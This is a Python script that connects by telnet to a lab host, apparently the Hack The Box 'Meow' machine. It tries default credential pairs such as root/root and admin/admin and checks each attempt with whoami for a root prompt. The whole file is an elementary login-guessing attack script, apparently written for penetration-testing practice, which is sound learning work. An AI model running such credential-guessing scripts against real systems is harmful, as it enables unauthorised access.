#!/usr/bin/env python3
"""
Telnet client for Meow machine - tries multiple approaches
"""
import socket
import time
import sys

target = "10.129.125.16"
port = 23

def recv_with_timeout(sock, timeout=2):
    """Receive data with timeout"""
    sock.settimeout(timeout)
    try:
        return sock.recv(4096)
    except:
        return b""

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    sock.connect((target, port))
    
    print("Connected. Waiting for banner...")
    time.sleep(2)
    
    # Receive initial data (negotiations + banner)
    data = recv_with_timeout(sock, 2)
    print(f"Initial data: {data}")
    
    # Try different login approaches
    attempts = [
        ("root", "root"),
        ("admin", "admin"), 
        ("", ""),  # No credentials
        ("\n", "\n"),  # Just newlines
    ]
    
    for username, password in attempts:
        print(f"\n--- Trying: '{username}' / '{password}' ---")
        
        if username:
            sock.sendall(f"{username}\n".encode())
            time.sleep(1)
            resp = recv_with_timeout(sock, 1)
            if resp:
                print(f"Response: {resp}")
        
        if password:
            sock.sendall(f"{password}\n".encode())
            time.sleep(1)
            resp = recv_with_timeout(sock, 1)
            if resp:
                print(f"Response: {resp}")
        
        # Try a command to see if we're logged in
        sock.sendall(b"whoami\n")
        time.sleep(1)
        resp = recv_with_timeout(sock, 1)
        if resp:
            print(f"Command response: {resp}")
            if b"root" in resp or b"#" in resp:
                print("[+] SUCCESS!")
                break
    
    sock.close()
    
except Exception as e:
    print(f"Error: {e}")
    import traceback
    traceback.print_exc()